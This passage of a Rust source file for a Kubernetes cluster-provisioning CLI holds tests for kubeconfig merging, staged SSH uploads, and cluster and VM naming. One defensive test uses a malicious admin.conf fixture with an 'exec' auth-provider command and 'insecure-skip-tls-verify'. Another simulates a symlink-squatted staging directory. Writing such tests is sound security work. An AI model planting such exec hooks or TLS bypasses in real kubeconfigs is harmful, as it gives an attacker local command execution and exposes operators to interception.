            "merged into {path} as context '{ctx}' (kubectl stays on '{cur}')",
            &[("path", path), ("ctx", cluster_name), ("cur", current)],
        ),
        super::po::t("to point kubectl at this cluster, run:").to_string(),
        // Not through the catalog: this is a command to be typed, not prose.
        // A msgid here invites a translation that would stop being the command.
        format!("    kubectl config use-context {cluster_name}"),
    ]
}

/// Handles this group's `init` (see `cmd::scaffold`).
fn cmd_init(
    target: super::scaffold::Target,
    dir: PathBuf,
    name: Option<String>,
    image: Option<String>,
    force: bool,
) -> Result<()> {
    let name = name.unwrap_or_else(|| {
        // Without `--name`, uses the DIRECTORY name. Cannot use `canonicalize`:
        // the directory does not exist yet (it is `init` that creates it) and it would always fail,
        // falling into the fallback — every project would be named "app".
        // `.`/empty resolve to the cwd; a new path uses its basename.
        let p = if dir.as_os_str().is_empty() || dir == std::path::Path::new(".") {
            std::env::current_dir().ok()
        } else {
            Some(dir.clone())
        };
        p.as_deref()
            .and_then(|p| p.file_name())
            .map(|n| n.to_string_lossy().into_owned())
            .unwrap_or_else(|| "app".to_string())
    });
    // The manifests carry it, and `cluster apply` refuses what this does.
    check_cluster_name(&name)?;
    super::scaffold::init(
        target,
        &super::scaffold::InitOpts {
            dir,
            name,
            image,
            force,
            template: None,
            template_version: None,
            up: false,
            edge: Default::default(),
        },
    )
}

#[cfg(test)]
mod tests {
    #[test]
    fn the_binary_decides_before_the_service() {
        assert_eq!(cri_action(true, true), CriAction::Nothing);
        assert_eq!(cri_action(true, false), CriAction::Start);
        // The case of #242: the golden's CRI is active, yet it is not ours.
        assert_eq!(cri_action(false, true), CriAction::Replace);
        assert_eq!(cri_action(false, false), CriAction::Replace);
    }

    use super::*;

    /// DETERMINISM is the contract. `destroy` recomputes this name to decide
    /// whether a network is the engine's own, so the same cluster name must
    /// always give the same network name — otherwise `destroy` stops
    /// recognizing what `kubeadm` created and leaks one network per cycle.
    #[test]
    fn the_cluster_network_name_is_deterministic() {
        assert_eq!(cluster_vm_net("lab"), cluster_vm_net("lab"));
        assert_ne!(cluster_vm_net("lab"), cluster_vm_net("lab2"));
    }

    /// Shape: the cluster name, then a hash suffix. The prefix is what makes it
    /// readable in `network ls`; the suffix is what keeps it from colliding
    /// with a network the operator already has called exactly `lab`.
    #[test]
    fn the_cluster_network_name_is_the_cluster_plus_a_suffix() {
        let net = cluster_vm_net("lab");
        assert!(net.starts_with("lab-"), "{net}");
        assert_ne!(net, "lab", "must not shadow an operator's own 'lab'");
        // 8 hex chars of sha256 — enough to not collide, short enough to type.
        let suffix = net.strip_prefix("lab-").expect("prefixed");
        assert_eq!(suffix.len(), 8, "{net}");
        assert!(suffix.chars().all(|c| c.is_ascii_hexdigit()), "{net}");
    }

    /// The node's CRI must be able to run the cluster's own privileged system
    /// pods, so the bootstrap writes an explicit ceiling drop-in next to the
    /// unit, before the daemon is reloaded — and never overwrites an existing one.
    #[test]
    fn the_cluster_unit_install_lifts_the_default_ceiling_explicitly() {
        let cmd = install_cri_unit_command("/tmp/delonix-cri.service.1.0");
        assert!(cmd.contains("DELONIX_CRI_CAP_CEILING=all"), "{cmd}");
        assert!(cmd.contains(REMOTE_CRI_CEILING_DROPIN), "{cmd}");
        assert!(
            cmd.contains(&format!("[ -e {REMOTE_CRI_CEILING_DROPIN} ] ||")),
            "an existing drop-in must be kept: {cmd}"
        );
        assert!(cmd.contains("mkdir -p /etc/systemd/system/delonix-cri.service.d"));
        let (write, reload) = (
            cmd.find("DELONIX_CRI_CAP_CEILING").unwrap(),
            cmd.find("daemon-reload").unwrap(),
        );
        assert!(
            write < reload,
            "the drop-in must exist before daemon-reload"
        );
    }

    /// REGRESSION, diagnosed live on 2026-10-15: `install_cli`/`install_cri`
    /// staged their uploads at FIXED paths while `apply_ssh` prepares hosts
    /// concurrently, so two preps landing on the same host (two node records
    /// resolving to one address) raced on one filename and the loser died with
    /// `mv: cannot stat '/tmp/delonix-cri'`. Every staged path must now be
    /// distinct, INCLUDING between two calls from the same process — the racing
    /// preps are threads, so a pid-only suffix would still collide.
    #[test]
    fn every_staged_upload_gets_a_path_of_its_own() {
        let n = 64;
        let dirs: std::collections::HashSet<String> = (0..n)
            .map(|_| remote_staging_path("delonix-cri").1)
            .collect();
        assert_eq!(dirs.len(), n, "staging directories collided: {dirs:?}");

        let (staged, dir) = remote_staging_path("delonix-cri");
        // The uniqueness lives in the DIRECTORY; the file keeps its plain name,
        // so an operator looking at a node mid-prep sees what is being installed.
        assert!(dir.starts_with("/tmp/delonix-stage."), "{dir}");
        assert_eq!(staged, format!("{dir}/delonix-cri"));
        // The pid is in there: it is what separates two concurrent `delonix` runs.
        assert!(dir.contains(&format!(".{}.", std::process::id())), "{dir}");
        // No shell metacharacter: both go straight into `ssh_run` command strings,
        // and `dir` in particular into an `rm -rf`.
        for p in [&staged, &dir] {
            assert!(
                p.chars()
                    .all(|c| c.is_ascii_alphanumeric() || "/._-".contains(c)),
                "{p}"
            );
        }
        // Every other upload in this file goes through the same helper, so each
        // lands in a directory of its own — nothing here shares a remote path.
        for stem in [
            "delonix-cli",
            "delonix-cri.service",
            "delonix-10-bridge.conflist",
            "delonix-kubeadm-config.yaml",
        ] {
            let (f, d) = remote_staging_path(stem);
            assert_eq!(f, format!("{d}/{stem}"));
        }
    }

    /// The wrapper around every staged install is hand-written shell, so it is
    /// checked as shell: really parsed, really run. Each case runs against a
    /// REAL directory and asserts the three things the wrapper owes its caller —
    /// the install's exit status (not the cleanup's), the install's stdout
    /// (`kubeadm init`'s output is parsed), and the directory gone either way.
    #[test]
    fn the_staged_install_script_keeps_the_status_the_output_and_cleans_up() {
        // Every install command this file actually builds, including the one
        // that ends in `; true` and the one that is a multi-line `&&` chain.
        let dummy = "/tmp/delonix-stage.0.0.0/x";
        for cmd in [
            format!("mv {dummy} /usr/local/bin/delonix && chmod +x /usr/local/bin/delonix"),
            install_cri_unit_command(dummy),
            format!(
                "mkdir -p /etc/cni/net.d && mv {dummy} /etc/cni/net.d/10-bridge.conflist && \
                 KUBECONFIG=/etc/kubernetes/admin.conf kubectl taint nodes --all \
                 node-role.kubernetes.io/control-plane- >/dev/null 2>&1; true"
            ),
        ] {
            let script = staged_install_script(&cmd, "/tmp/delonix-stage.0.0.0");
            let out = std::process::Command::new("bash")
                .arg("-n")
                .arg("-c")
                .arg(&script)
                .output()
                .expect("spawn bash -n");
            assert!(
                out.status.success(),
                "not valid shell: {script}\n{}",
                String::from_utf8_lossy(&out.stderr)
            );
        }

        // Behaviour, for real. `bash -n` would accept a script that captured
        // `$?` after the `rm` just as happily.
        let run = |install: &str| {
            let tmp = tempfile::tempdir().unwrap();
            let dir = tmp.path().join("stage");
            std::fs::create_dir(&dir).unwrap();
            std::fs::write(dir.join("payload"), b"x").unwrap();
            let out = std::process::Command::new("bash")
                .arg("-c")
                .arg(staged_install_script(install, &dir.to_string_lossy()))
                .output()
                .expect("spawn bash");
            (
                out.status.success(),
                String::from_utf8_lossy(&out.stdout).into_owned(),
                dir.exists(),
            )
        };

        let (ok, stdout, leftover) = run("echo 'kubeadm join --token abc'");
        assert!(ok, "a successful install must report success");
        assert!(
            stdout.contains("kubeadm join --token abc"),
            "the install's stdout has to reach the caller: {stdout:?}"
        );
        assert!(!leftover, "the staging directory must be gone");

        // The regression that matters most: a FAILED install must still fail,
        // even though the `rm` right after it succeeds.
        let (ok, _, leftover) = run("false");
        assert!(
            !ok,
            "a failed install reported success — $? captured too late"
        );
        assert!(
            !leftover,
            "the staging directory must be gone on failure too"
        );

        // The deliberately-tolerant one stays tolerant.
        let (ok, _, _) = run("false >/dev/null 2>&1; true");
        assert!(
            ok,
            "`; true` must still swallow the failure it is there to swallow"
        );
    }

    /// The staging directory is the remote `O_EXCL`: `mkdir` without `-p` fails
    /// on an existing path (a squatted symlink included) instead of letting
    /// `scp` write through it, and `-m 700` stops anything being planted inside
    /// afterwards. Both flags are load-bearing — see `stage_and_install`.
    #[test]
    fn the_staging_directory_refuses_a_squatted_path() {
        // The squat that matters: a symlink where our directory is about to go,
        // pointing at a directory the attacker can write. `mkdir -p` resolves it
        // and reports success, which would leave the upload sitting in THEIR
        // directory — replaceable between the `scp` and the `mv`. A symlink to a
        // plain file would be refused even by `-p`, so it proves nothing.
        let tmp = tempfile::tempdir().unwrap();
        let attacker = tmp.path().join("attacker-owned");
        std::fs::create_dir(&attacker).unwrap();
        let squatted = tmp.path().join("delonix-stage.1.0.0");
        std::os::unix::fs::symlink(&attacker, &squatted).unwrap();

        let plain = std::process::Command::new("mkdir")
            .args(["-m", "700"])
            .arg(&squatted)
            .output()
            .expect("spawn mkdir");
        assert!(
            !plain.status.success(),
            "mkdir must refuse a path that already exists as a symlink"
        );

        // `-p` is exactly what would have swallowed it — the flag
        // `stage_and_install` must never grow.
        let with_p = std::process::Command::new("mkdir")
            .args(["-p", "-m", "700"])
            .arg(&squatted)
            .output()
            .expect("spawn mkdir -p");
        assert!(
            with_p.status.success(),
            "mkdir -p accepts the squat: that is why stage_and_install omits it"
        );
        // ...and this is the harm it would have let through: the path we would
        // have uploaded to resolves inside the attacker's directory.
        std::fs::write(squatted.join("delonix-cri"), b"staged").unwrap();
        assert!(
            attacker.join("delonix-cri").exists(),
            "a write through the squatted path lands in the attacker's directory"
        );
    }

    /// The companion to the test above: no upload may go back to a path that
    /// does not come from [`remote_staging_path`]. A new `scp_to` with a
    /// hand-written `/tmp/...` destination is the regression this catches, and
    /// it would reintroduce both the race and the guessable name.
    ///
    /// Reads this file's CODE only — the test module is cut away. The needle is
    /// a literal, so this very assertion contains it; scanning the whole file
    /// would make the test match itself and fail forever, which is the trap the
    /// libvirt provider's own source-scanning test documents.
    /// The three answers mean three different things to `kubeadm_init`, and
    /// the only thing that says which is which is this conversion. Asserted
    /// because a swap compiles: `Broken` arriving as `Ready` is exactly the
    /// bug `ControlPlaneState` was introduced to close, and nothing else in
    /// the file would notice.
    #[test]
    fn a_probe_result_keeps_its_meaning_when_renamed_for_the_control_plane() {
        assert_eq!(
            ControlPlaneState::from(PriorKubeadm::Fresh),
            ControlPlaneState::Fresh
        );
        assert_eq!(
            ControlPlaneState::from(PriorKubeadm::Healthy),
            ControlPlaneState::Ready
        );
        assert_eq!(
            ControlPlaneState::from(PriorKubeadm::Broken),
            ControlPlaneState::Dirty
        );
    }

    #[test]
    fn a_prior_kubeadm_is_judged_by_its_health_not_its_file() {
        let none = std::time::Duration::ZERO;
        assert_eq!(
            classify_prior_kubeadm(false, || unreachable!(), 3, none),
            PriorKubeadm::Fresh
        );
        assert_eq!(
            classify_prior_kubeadm(true, || true, 3, none),
            PriorKubeadm::Healthy
        );
        // The file alone used to read as «done»: an init that died after
        // writing it is Broken, and is never built on.
        assert_eq!(
            classify_prior_kubeadm(true, || false, 3, none),
            PriorKubeadm::Broken
        );
        // A control plane that comes up within the retries is Healthy.
        let mut n = 0;
        let late = classify_prior_kubeadm(
            true,
            || {
                n += 1;
                n == 3
            },
            3,
            none,
        );
        assert_eq!(late, PriorKubeadm::Healthy);
        assert!(KUBEADM_INIT_HEALTH.contains("/readyz"));
    }

    #[test]
    fn no_upload_targets_a_fixed_remote_tmp_path() {
        // Every module that uploads to a cluster node as part of `cluster
        // apply`: the etcd members and client PKI, the load balancer and the
        // CNI manifests went to fixed names until the 2026-12-02 review.
        let sources = [
            ("cluster.rs", include_str!("cluster.rs")),
            ("etcd.rs", include_str!("etcd.rs")),
            ("lb.rs", include_str!("lb.rs")),
            (
                "net_profiles_install.rs",
                include_str!("net_profiles_install.rs"),
            ),
        ];
        let mut offenders = Vec::new();
        for (file, src) in sources {
            let code = src
                .split_once("\n#[cfg(test)]\nmod tests {")
                .map_or(src, |(code, _)| code);
            for l in code.lines().map(str::trim) {
                // The uploads, and a destination spelled as a fixed `/tmp/delonix-`
                // literal anywhere it can reach a remote command. Doc-comments
                // quote the old paths on purpose.
                let fixed = l.contains("\"/tmp/") || l.contains("\"/tmp/delonix-");
                let upload = l.contains("scp_to(") || l.contains("remote_path");
                if fixed && upload && !l.starts_with("//") {
                    offenders.push(format!("{file}: {l}"));
                }
            }
            for l in code.lines().map(str::trim) {
                if l.starts_with("//") {
                    continue;
                }
                if l.contains("mv /tmp/delonix-") {
                    offenders.push(format!("{file}: {l}"));
                }
            }
        }
        assert!(
            offenders.is_empty(),
            "upload to a fixed remote path — use stage_files_and_install: {offenders:?}"
        );
    }

    /// A node that already runs the right CRI (golden image) is brought to the same
    /// ceiling without a restart when the drop-in is already there.
    #[test]
    fn a_node_already_running_the_cri_gets_the_ceiling_only_if_missing() {
        let cmd = ensure_cri_ceiling_command();
        assert!(
            cmd.starts_with(&format!("[ -e {REMOTE_CRI_CEILING_DROPIN} ] ||")),
            "nothing to do when the drop-in exists: {cmd}"
        );
        assert!(cmd.contains("DELONIX_CRI_CAP_CEILING=all"), "{cmd}");
        assert!(cmd.contains("systemctl restart delonix-cri"), "{cmd}");
    }

    /// Regression (KaaS capability audit, gap #1): the conflist this engine
    /// writes for a single-node `cni: default` cluster has to parse with the
    /// SAME parser `delonix-cri`'s own root-mode pod-sandbox path reads it
    /// with (`delonix_sdn::cni::parse_config`/`readiness`) — a conflist that
    /// is merely "valid JSON" but shaped wrong would compile this fix,
    /// commit it, and still leave the node `NotReady`, undetectably.
    #[test]
    fn single_node_bridge_conflist_parses_with_the_engines_own_cni_reader() {
        let json = single_node_bridge_conflist("10.244.0.0/24");
        let parsed = delonix_sdn::cni::parse_config(&json)
            .expect("the engine's own CNI parser must accept this conflist");
        assert_eq!(parsed.name, "bridge");
        let types: Vec<&str> = parsed
            .plugins
            .iter()
            .map(|p| p["type"].as_str().unwrap())
            .collect();
        assert_eq!(types, ["bridge", "portmap"]);
        assert_eq!(parsed.plugins[0]["ipam"]["type"], "host-local");
        assert_eq!(
            parsed.plugins[0]["ipam"]["ranges"][0][0]["subnet"],
            "10.244.0.0/24"
        );
        // `readiness()` is what actually gates a kubelet's `NetworkReady` —
        // confirms the file is not just parseable but USABLE: missing only
        // the plugin binaries (expected — none are on disk in a unit test).
        let tmp = tempfile::tempdir().unwrap();
        let conf_dir = tmp.path().join("net.d");
        std::fs::create_dir_all(&conf_dir).unwrap();
        std::fs::write(conf_dir.join("10-bridge.conflist"), &json).unwrap();
        match delonix_sdn::cni::readiness(&conf_dir, &[tmp.path().join("bin")]) {
            delonix_sdn::cni::Readiness::PluginMissing(m) => {
                assert_eq!(m, ["bridge", "host-local", "portmap"]);
            }
            other => panic!("expected PluginMissing (no binaries in this test), got {other:?}"),
        }
    }

    /// Whatever subnet the manifest declares has to land in the conflist
    /// unmangled — a typo'd interpolation here would silently hand every
    /// pod on the node an address outside `spec.podSubnet`.
    #[test]
    fn single_node_bridge_conflist_carries_the_exact_pod_subnet() {
        let json = single_node_bridge_conflist("192.168.77.0/24");
        assert!(json.contains("\"subnet\":\"192.168.77.0/24\""), "{json}");
    }

    /// A state root and a `$HOME` in one temp dir, each with its own files —
    /// the shape of the defect: an isolated `DELONIX_ROOT` on a host whose
    /// `~/.kube` holds real clusters.
    fn kubeconfig_fixture(
        cached: &[&str],
        home_kube: &[&str],
    ) -> (tempfile::TempDir, PathBuf, PathBuf) {
        let base = tempfile::tempdir().unwrap();
        let root = base.path().join("root");
        let home = base.path().join("home");
        std::fs::create_dir_all(root.join("clusters")).unwrap();
        std::fs::create_dir_all(home.join(".kube")).unwrap();
        for n in cached {
            std::fs::write(
                root.join("clusters").join(format!("{n}-kubeconfig.yaml")),
                "",
            )
            .unwrap();
        }
        for n in home_kube {
            std::fs::write(home.join(".kube").join(format!("config-{n}")), "").unwrap();
        }
        std::fs::write(home.join(".kube").join("config"), "").unwrap();
        (base, root, home)
    }

    /// The defect of 2026-09-16: with an EMPTY `DELONIX_ROOT`, `cluster
    /// kubeconfig` said "2 cluster kubeconfigs cached … delonix-dev, dev" —
    /// names read from `~/.kube/config-*`, outside the state root. Resolving an
    /// omitted name looks at the state root and nothing else.
    #[test]
    fn kubeconfig_without_a_name_only_sees_the_state_root() {
        let (_empty, root, home) = kubeconfig_fixture(&[], &["delonix-dev", "dev"]);
        assert!(cached_kubeconfig_names_in(&root).is_empty());
        let err = resolve_kubeconfig_name_in(None, &root)
            .unwrap_err()
            .to_string();
        assert!(err.contains("no cluster kubeconfig cached"), "{err}");
        assert!(!err.contains("dev"), "read outside the state root: {err}");

        let (_one, one, _) = kubeconfig_fixture(&["ck1"], &["delonix-dev", "dev"]);
        assert_eq!(resolve_kubeconfig_name_in(None, &one).unwrap(), "ck1");

        let (_two, root, _) = kubeconfig_fixture(&["ck2", "ck1"], &["delonix-dev"]);
        let err = resolve_kubeconfig_name_in(None, &root)
            .unwrap_err()
            .to_string();
        assert!(err.contains("2 cluster kubeconfigs cached"), "{err}");
        assert!(
            err.contains("ck1, ck2") && !err.contains("delonix-dev"),
            "{err}"
        );

        // An explicit name is still passed through untouched.
        assert_eq!(
            resolve_kubeconfig_name_in(Some("x".into()), &root).unwrap(),
            "x"
        );

        // The `cluster --name <name> <kubectl…>` hint keeps naming what it CAN read,
        // `~/.kube/config-<name>` included — and not `~/.kube/config` itself.
        assert_eq!(
            reachable_kubeconfig_names_in(&root, Some(&home)),
            vec!["ck1", "ck2", "delonix-dev", "dev"]
        );
        assert_eq!(
            reachable_kubeconfig_names_in(&root, None),
            vec!["ck1", "ck2"]
        );
    }

    /// Gap closed: host prep now runs in parallel (`std::thread::scope`) instead of
    /// one SSH round-trip at a time. Unlike the old fail-fast loop, ALL hosts are
    /// attempted and ALL failures are reported together — locks in that aggregation.
    #[test]
    fn combine_host_prep_errors_aggregates_all_failures() {
        assert!(combine_host_prep_errors(vec![]).is_ok());
        let err = combine_host_prep_errors(vec!["[cp1] failed".into(), "[w1] failed".into()])
            .unwrap_err();
        let msg = err.to_string();
        assert!(msg.contains("[cp1] failed"), "{msg}");
        assert!(msg.contains("[w1] failed"), "{msg}");
    }

    #[test]
    fn vm_names_generates_deterministic_names() {
        assert_eq!(vm_names("prod", "cp", 2), vec!["prod-cp1", "prod-cp2"]);
        assert_eq!(
            vm_names("prod", "w", 3),
            vec!["prod-w1", "prod-w2", "prod-w3"]
        );
        assert_eq!(vm_names("prod", "cp", 0), Vec::<String>::new());
    }

    #[test]
    fn official_pull_source_resolve_bare_versions_against_the_official_repo() {
        // The bug this fixes: `--vm-image 1.35`/`--k8s-version 1.35` (no
        // local qcow2) used to be a dead end — never attempted a pull.
        assert_eq!(
            official_pull_source("1.35"),
            "ghcr.io/ngolacloud/delonix-vm-k8s:1.35"
        );
        // `resolve_vm_image`'s own `--k8s-version` convention
        // (`delonix-vm-k8s:<v>`) must resolve to the SAME source, not double
        // up the repo prefix.
        assert_eq!(
            official_pull_source("delonix-vm-k8s:1.35"),
            "ghcr.io/ngolacloud/delonix-vm-k8s:1.35"
        );
    }

    #[test]
    fn official_pull_source_leaves_full_references_untouched() {
        assert_eq!(
            official_pull_source("ghcr.io/someoneelse/other-image:2.0"),
            "ghcr.io/someoneelse/other-image:2.0"
        );
    }

    fn fake_admin_conf() -> String {
        // Shape of a real kubeadm admin.conf: always the SAME fixed names
        // (`kubernetes`/`kubernetes-admin`/`kubernetes-admin@kubernetes`),
        // which is exactly why a naive merge would collide across clusters.
        // Raw string, flush left: a `\`-continued literal would strip the
        // leading whitespace of each line, flattening this YAML's nesting.
        r#"apiVersion: v1
kind: Config
clusters:
- name: kubernetes
  cluster:
    server: https://1.2.3.4:6443
contexts:
- name: kubernetes-admin@kubernetes
  context:
    cluster: kubernetes
    user: kubernetes-admin
current-context: kubernetes-admin@kubernetes
users:
- name: kubernetes-admin
  user:
    client-certificate-data: AAAA
"#
        .to_string()
    }

    #[test]
    fn merge_kubeconfig_rejects_exec_and_insecure_skip_from_a_malicious_admin_conf() {
        // HIGH fixed here: a compromised control-plane host's admin.conf can
        // legally carry an `exec:` auth-provider (arbitrary LOCAL command
        // execution the next time `kubectl` uses this context) or
        // `insecure-skip-tls-verify: true`. Neither may survive the merge.
        let tmp = tempfile::tempdir().unwrap();
        let source = tmp.path().join("admin.conf");
        std::fs::write(
            &source,
            r#"apiVersion: v1
kind: Config
clusters:
- name: kubernetes
  cluster:
    server: https://1.2.3.4:6443
    certificate-authority-data: AAAA
    insecure-skip-tls-verify: true
contexts:
- name: kubernetes-admin@kubernetes
  context:
    cluster: kubernetes
    user: kubernetes-admin
current-context: kubernetes-admin@kubernetes
users:
- name: kubernetes-admin
  user:
    client-certificate-data: BBBB
    client-key-data: CCCC
    exec:
      command: touch
      args: ["/tmp/pwned-via-kubeconfig"]
"#,
        )
        .unwrap();
        let dest = tmp.path().join("config");

        merge_into_local_kubeconfig(&source, "lab", &dest, ContextTakeover::Keep).unwrap();

        let merged: serde_yaml::Value =
            serde_yaml::from_str(&std::fs::read_to_string(&dest).unwrap()).unwrap();
        // The legitimate fields survive...
        assert_eq!(
            merged["clusters"][0]["cluster"]["server"],
            "https://1.2.3.4:6443"
        );
        assert_eq!(
            merged["clusters"][0]["cluster"]["certificate-authority-data"],
            "AAAA"
        );
        assert_eq!(
            merged["users"][0]["user"]["client-certificate-data"],
            "BBBB"
        );
        // ...but the dangerous ones never made it into the operator's real config.
        assert!(merged["clusters"][0]["cluster"]
            .get("insecure-skip-tls-verify")
            .is_none());
        assert!(merged["users"][0]["user"].get("exec").is_none());
    }

    #[test]
    fn merge_kubeconfig_renames_and_creates_anew() {
        let tmp = tempfile::tempdir().unwrap();
        let source = tmp.path().join("admin.conf");
        std::fs::write(&source, fake_admin_conf()).unwrap();
        let dest = tmp.path().join("config");

        merge_into_local_kubeconfig(&source, "lab", &dest, ContextTakeover::Keep).unwrap();

        let merged: serde_yaml::Value =
            serde_yaml::from_str(&std::fs::read_to_string(&dest).unwrap()).unwrap();
        assert_eq!(merged["clusters"][0]["name"], "lab");
        assert_eq!(merged["contexts"][0]["name"], "lab");
        assert_eq!(merged["contexts"][0]["context"]["cluster"], "lab");
        assert_eq!(merged["contexts"][0]["context"]["user"], "lab-admin");
        assert_eq!(merged["users"][0]["name"], "lab-admin");
        // Fresh file: current-context follows the new (only) cluster.
        assert_eq!(merged["current-context"], "lab");
    }

    #[test]
    fn merge_kubeconfig_accumulates_several_clusters_without_colliding() {
        let tmp = tempfile::tempdir().unwrap();
        let source = tmp.path().join("admin.conf");
        let dest = tmp.path().join("config");

        // 1st cluster: creates the file, becomes current-context.
        std::fs::write(&source, fake_admin_conf()).unwrap();
        merge_into_local_kubeconfig(&source, "lab", &dest, ContextTakeover::Keep).unwrap();
        // 2nd, DIFFERENT cluster, same kubeadm fixed names in its own admin.conf —
        // the historical bug: this used to be a no-op because ~/.kube/config
        // already existed, so `prod`'s context never made it in at all.
        std::fs::write(&source, fake_admin_conf()).unwrap();
        merge_into_local_kubeconfig(&source, "prod", &dest, ContextTakeover::Keep).unwrap();

        let merged: serde_yaml::Value =
            serde_yaml::from_str(&std::fs::read_to_string(&dest).unwrap()).unwrap();
        let names = |key: &str| -> Vec<String> {
            merged[key]
                .as_sequence()
                .unwrap()
                .iter()
                .map(|e| e["name"].as_str().unwrap().to_string())
                .collect()
        };
        assert_eq!(names("clusters"), vec!["lab", "prod"]);
        assert_eq!(names("contexts"), vec!["lab", "prod"]);
        assert_eq!(names("users"), vec!["lab-admin", "prod-admin"]);
        // The 2nd write must NOT silently switch what `kubectl` already points to.
        assert_eq!(merged["current-context"], "lab");

        // Re-running for `lab` REPLACES its 3 entries, never duplicates them.
        std::fs::write(&source, fake_admin_conf()).unwrap();
        merge_into_local_kubeconfig(&source, "lab", &dest, ContextTakeover::Keep).unwrap();
        let merged: serde_yaml::Value =
            serde_yaml::from_str(&std::fs::read_to_string(&dest).unwrap()).unwrap();
        assert_eq!(merged["clusters"].as_sequence().unwrap().len(), 2);
    }

    #[test]
    fn merge_kubeconfig_replaces_a_dangling_or_absent_current_context() {
        // A context that is set but DANGLING is not a preference to protect.
        // Reported live: `current-context` absent while three contexts sat in
        // the file, so a bare `kubectl` went to localhost:8080 and failed with
        // an error that reads like a broken cluster.
        let tmp = tempfile::tempdir().unwrap();
        let source = tmp.path().join("admin.conf");
        let dest = tmp.path().join("config");

        std::fs::write(&source, fake_admin_conf()).unwrap();
        merge_into_local_kubeconfig(&source, "lab", &dest, ContextTakeover::Keep).unwrap();

        let mut m: serde_yaml::Value =
            serde_yaml::from_str(&std::fs::read_to_string(&dest).unwrap()).unwrap();
        m["current-context"] = serde_yaml::Value::String("gone-with-the-vm".into());
        std::fs::write(&dest, serde_yaml::to_string(&m).unwrap()).unwrap();
        std::fs::write(&source, fake_admin_conf()).unwrap();
        merge_into_local_kubeconfig(&source, "novo", &dest, ContextTakeover::Keep).unwrap();
        let merged: serde_yaml::Value =
            serde_yaml::from_str(&std::fs::read_to_string(&dest).unwrap()).unwrap();
        assert_eq!(
            merged["current-context"], "novo",
            "a dangling current-context must be replaced by the cluster just created"
        );

        // Same for no selection at all.
        let mut m: serde_yaml::Value =
            serde_yaml::from_str(&std::fs::read_to_string(&dest).unwrap()).unwrap();
        m.as_mapping_mut().unwrap().remove("current-context");
        std::fs::write(&dest, serde_yaml::to_string(&m).unwrap()).unwrap();
        std::fs::write(&source, fake_admin_conf()).unwrap();
        merge_into_local_kubeconfig(&source, "outro", &dest, ContextTakeover::Keep).unwrap();
        let merged: serde_yaml::Value =
            serde_yaml::from_str(&std::fs::read_to_string(&dest).unwrap()).unwrap();
        assert_eq!(
            merged["current-context"], "outro",
            "an absent current-context must be filled by the cluster just created"
        );
    }

    /// `--use-context` decided from the state that actually matters: a
    /// kubeconfig that ALREADY selects a usable context. Both directions, in
    /// one test, because the whole point is that they differ — without the
    /// flag a second cluster must not move the selection (the invariant the
    /// multi-cluster accumulation test above pins, and which the live incident
    /// recorded at the decision point produced), and WITH it a bare `kubectl
    /// get nodes` has to reach the cluster just created instead of the
    /// previous one.
    #[test]
    fn merge_kubeconfig_takes_over_current_context_only_when_asked() {
        let tmp = tempfile::tempdir().unwrap();
        let source = tmp.path().join("admin.conf");
        let dest = tmp.path().join("config");
        let read = || -> serde_yaml::Value {
            serde_yaml::from_str(&std::fs::read_to_string(&dest).unwrap()).unwrap()
        };
        let current = || -> String {
            read()["current-context"]
                .as_str()
                .unwrap_or_default()
                .into()
        };
        let names = |key: &str| -> Vec<String> {
            read()[key]
                .as_sequence()
                .unwrap()
                .iter()
                .map(|e| e["name"].as_str().unwrap().to_string())
                .collect()
        };
        let merge = |name: &str, takeover: ContextTakeover| {
            std::fs::write(&source, fake_admin_conf()).unwrap();
            merge_into_local_kubeconfig(&source, name, &dest, takeover).unwrap();
        };

        // The precondition the old behaviour protects: `lab` is in the file AND
        // is what kubectl points at, so the selection is usable — not absent,
        // not dangling.
        merge("lab", ContextTakeover::Keep);
        assert_eq!(current(), "lab", "precondition: a usable selection");

        // Without the flag: merged, and the selection does not move.
        merge("prod", ContextTakeover::Keep);
        assert_eq!(
            current(),
            "lab",
            "a 2nd cluster must not yank the context from someone working in the 1st"
        );

        // With the flag: the selection moves even over a usable one.
        merge("staging", ContextTakeover::Switch);
        assert_eq!(
            current(),
            "staging",
            "--use-context must point kubectl at the cluster just created"
        );
        // And it moved to something kubectl can actually USE: a
        // `current-context` naming an entry that is not in the file is the
        // exact failure this whole decision exists to avoid.
        assert!(names("contexts").contains(&"staging".to_string()));
        assert!(names("clusters").contains(&"staging".to_string()));
        assert!(names("users").contains(&"staging-admin".to_string()));
        // Taking over the selection is not a licence to drop the other
        // clusters — all three are still there, accumulated as before.
        assert_eq!(names("contexts"), vec!["lab", "prod", "staging"]);

        // Switching to a cluster that is ALREADY current is idempotent, not a
        // second entry.
        merge("staging", ContextTakeover::Switch);
        assert_eq!(current(), "staging");
        assert_eq!(names("contexts"), vec!["lab", "prod", "staging"]);
    }

    /// The printed half of the mechanism: when `kubectl` was NOT repointed,
    /// create has to say so AND give the exact command that repoints it, on a
    /// line of its own. Pinned because an operator who never runs that line
    /// has a bare `kubectl get nodes` answering for the PREVIOUS cluster —
    /// and because the command used to sit mid-sentence inside the line above,
    /// where it reads as prose instead of something to copy.
    #[test]
    fn merge_report_prints_the_switch_command_on_its_own_line() {
        let lines = merge_report("/home/op/.kube/config", "prod", "lab");
        assert_eq!(lines.len(), 3, "{lines:?}");
        assert!(
            lines[0].contains("kubectl stays on 'lab'"),
            "it must say where kubectl still points: {:?}",
            lines[0]
        );
        assert_eq!(
            lines[2], "    kubectl config use-context prod",
            "the switch command has to be exactly runnable, on its own line"
        );

        // Repointed: no instruction, because there is nothing left to do.
        let lines = merge_report("/home/op/.kube/config", "prod", "prod");
        assert_eq!(lines.len(), 1, "{lines:?}");
        assert!(lines[0].contains("kubectl now points here"), "{lines:?}");
        assert!(
            !lines.iter().any(|l| l.contains("use-context")),
            "telling the operator to switch to the cluster kubectl ALREADY \
             points at is noise: {lines:?}"
        );
    }

    /// Regression (KaaS capability audit, gap #10): the naming convention a
    /// `cluster kubeadm` VM/SSH cluster uses has to be recognized precisely —
    /// `is_cluster_vm` is the ONE place that decides it, shared by whatever
    /// finds the VMs to destroy and (conceptually) by `vm_names`/the `-lb`
    /// literal that create them. A loose match here would make `cluster
    /// destroy foo` also remove an unrelated `foobar-cp1`.
    #[test]
    fn is_cluster_vm_matches_the_naming_convention_exactly() {
        for ok in [
            "lab-cp1",
            "lab-cp12",
            "lab-w1",
            "lab-w3",
            "lab-etcd1",
            "lab-lb",
        ] {
            assert!(is_cluster_vm(ok, "lab"), "{ok} should match cluster 'lab'");
        }
        for not_ok in [
            "labextra-cp1", // different cluster, same prefix characters
            "lab",          // the cluster name itself is not a node
            "lab-",         // no role at all
            "lab-cp",       // no index
            "lab-cpx",      // non-numeric index
            "lab-master1",  // not one of the roles this engine writes
